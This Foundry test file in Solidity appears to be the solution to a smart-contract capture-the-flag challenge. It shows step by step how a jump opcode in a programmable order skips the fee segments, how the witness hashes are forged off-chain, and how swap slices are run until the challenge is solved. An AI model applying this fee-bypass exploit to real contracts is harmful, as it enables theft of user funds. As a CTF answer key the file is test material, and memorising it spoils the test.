// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import "source/Challenge.sol";
import "../src/Solve.sol";

contract SolveTest is Test {
    // -----------------------------------------------------------------------
    // State — track execution-window state across slices
    // -----------------------------------------------------------------------
    bytes32 public programHash;
    bytes32 public draftWitness;
    bytes32 public checkpointAnchor;
    uint256 public spentIn;
    uint256 public receivedOut;
    uint256 public sliceCount;

    // -----------------------------------------------------------------------
    // Test
    // -----------------------------------------------------------------------

    function testExploit() public {
        // ----------------------------------------------------------------
        // 1. Deploy a fresh challenge
        // ----------------------------------------------------------------
        Challenge challenge = new Challenge();

        address attacker = address(this);

        // ALL calls that touch _activeLearner() use tx.origin.
        // vm.startPrank(addr, txOrigin) sets BOTH msg.sender AND tx.origin.
        vm.startPrank(attacker, attacker);

        // ----------------------------------------------------------------
        // 2. Register + init (mints 12 vIN, approves challenge for tokenIn)
        // ----------------------------------------------------------------
        challenge.register();

        // Approve challenge to pull tokenIn during executeExecutionSlice
        challenge.tokenIn().approve(address(challenge), 12 ether);

        // ----------------------------------------------------------------
        // 3. Choose a deadline well past "now + 5 minutes"
        // ----------------------------------------------------------------
        uint40 deadline = uint40(block.timestamp + 2 hours);

        // ----------------------------------------------------------------
        // 4. Build program draft — OP_JUMP to byte 33 (OP_XYC_SWAP), bypassing fees
        // ----------------------------------------------------------------
        challenge.beginProgramDraft(deadline);

        challenge.stageControlOpcode(3);          // OP_JUMP
        challenge.stageControlToken(address(0));  // OP_JUMP requires address(0)
        challenge.stageControlTarget(33);         // jump to OP_XYC_SWAP at offset 33

        // Derive trace3 to compute controlNote
        bytes32 trace0 = SolveLib.traceAfterBegin(attacker, address(challenge), deadline);
        bytes32 trace1 = SolveLib.traceAfterControlOpcode(trace0);
        bytes32 trace2 = SolveLib.traceAfterControlToken(trace1);
        bytes32 trace3 = SolveLib.traceAfterControlTarget(trace2);

        bytes32 controlNote = SolveLib.computeControlNote(
            attacker,
            address(challenge),
            deadline,
            trace3,
            12 ether,  // baselineIn
            12 ether,  // budget
            SolveLib.problemHash()
        );

        challenge.commitControlSegment(controlNote);

        challenge.appendFlatFeeSegment(1000);
        challenge.appendProgressiveFeeSegment(600);
        challenge.appendProtocolFeeSegment(1000);
        challenge.appendSaltSegment(bytes8(0));
        challenge.appendSwapSegment();

        // ----------------------------------------------------------------
        // 5. Commit program draft and record programHash
        // ----------------------------------------------------------------
        programHash = challenge.commitProgramDraft();

        // Verify our off-chain computation matches
        bytes32 expectedProgramHash = SolveLib.computeProgramHash(deadline);
        assertEq(programHash, expectedProgramHash, "programHash mismatch");

        // ----------------------------------------------------------------
        // 6. Attest program draft
        // ----------------------------------------------------------------
        draftWitness = SolveLib.computeDraftWitness(
            attacker,
            address(challenge),
            challenge.programmableOrderId(),
            programHash,
            12 ether,  // baselineIn
            0,         // baselineOut
            12 ether,  // budget
            SolveLib.problemHash()
        );

        challenge.attestProgramDraft(draftWitness);

        // ----------------------------------------------------------------
        // 7. Arm execution window
        // ----------------------------------------------------------------
        bytes32 armWitness = SolveLib.computeExecutionWindowArm(
            attacker,
            address(challenge),
            challenge.programmableOrderId(),
            programHash,
            draftWitness,
            12 ether,  // baselineIn
            0,         // baselineOut
            12 ether,  // budget
            SolveLib.problemHash()
        );

        challenge.armExecutionWindow(armWitness);

        // ----------------------------------------------------------------
        // 8. Open execution window and record initial checkpointAnchor
        // ----------------------------------------------------------------
        challenge.openExecutionWindow(challenge.programmableOrderId());

        checkpointAnchor = SolveLib.computeInitialCheckpointAnchor(
            attacker,
            challenge.programmableOrderId(),
            programHash,
            12 ether,  // baselineIn
            0          // baselineOut
        );

        spentIn      = 0;
        receivedOut  = 0;
        sliceCount   = 0;

        // ----------------------------------------------------------------
        // 9. Execute 3 slices (each with fills=4, amountIn=4 ether)
        //    amountOut per slice ~ (4e18 * 1200e18) / (40e18 + 4e18) ~ 109.09e18
        //    3 slices ~ 327.27e18 > 300e18 (REQUIRED_OUT_DELTA)
        // ----------------------------------------------------------------
        _doSlice(challenge, attacker, 4);
        _doSlice(challenge, attacker, 4);
        _doSlice(challenge, attacker, 4);

        // ----------------------------------------------------------------
        // 10. Pre-finalize
        // ----------------------------------------------------------------
        bytes32 preFinalWitness = SolveLib.computePreFinalizeWitness(
            attacker,
            address(challenge),
            challenge.programmableOrderId(),
            checkpointAnchor,
            sliceCount,
            spentIn,
            receivedOut,
            programHash
        );

        challenge.preFinalizeExecutionWindow(preFinalWitness);

        // ----------------------------------------------------------------
        // 11. Finalize (transfers vOUT tokens to attacker)
        // ----------------------------------------------------------------
        challenge.finalizeExecutionWindow();

        // ----------------------------------------------------------------
        // 12. Seal execution window (same hash formula as preFinalizeWitness)
        // ----------------------------------------------------------------
        challenge.sealExecutionWindow(preFinalWitness);

        // ----------------------------------------------------------------
        // 13. Solve
        // ----------------------------------------------------------------
        challenge.solve();

        vm.stopPrank();

        assertTrue(challenge.isSolved(), "challenge not solved");
    }

    // -----------------------------------------------------------------------
    // Internal helper: stage + execute + checkpoint a single slice
    // -----------------------------------------------------------------------

    function _doSlice(
        Challenge challenge,
        address attacker,
        uint256 fills
    ) internal {
        uint256 orderId = challenge.programmableOrderId();

        // --- stageExecutionSlice ---
        bytes32 sliceNote = SolveLib.computeExecutionSliceNote(
            attacker,
            address(challenge),
            orderId,
            checkpointAnchor,
            sliceCount + 1,  // nextSliceCount
            fills,
            programHash,
            draftWitness
        );

        challenge.stageExecutionSlice(fills, sliceNote);

        // --- executeExecutionSlice ---
        (, uint256 amountOut) = challenge.executeExecutionSlice(fills);
        uint256 amountIn = fills * 1 ether; // ORDER_IN_PER_FILL = 1 ether

        // --- checkpointExecution ---
        bytes32 cpWitness = SolveLib.computeCheckpointWitness(
            attacker,
            orderId,
            checkpointAnchor,
            sliceCount + 1,           // nextSliceCount (pre-update)
            spentIn + amountIn,       // totalSpentIn   (post-execute accumulated)
            receivedOut + amountOut,  // totalReceivedOut (post-execute accumulated)
            programHash
        );

        challenge.checkpointExecution(cpWitness);

        // Update local state to match on-chain POST-update values
        spentIn      += amountIn;
        receivedOut  += amountOut;
        sliceCount   += 1;

        checkpointAnchor = SolveLib.updateCheckpointAnchor(
            checkpointAnchor,
            cpWitness,
            sliceCount,   // POST-update
            spentIn,      // POST-update
            receivedOut   // POST-update
        );
    }
}
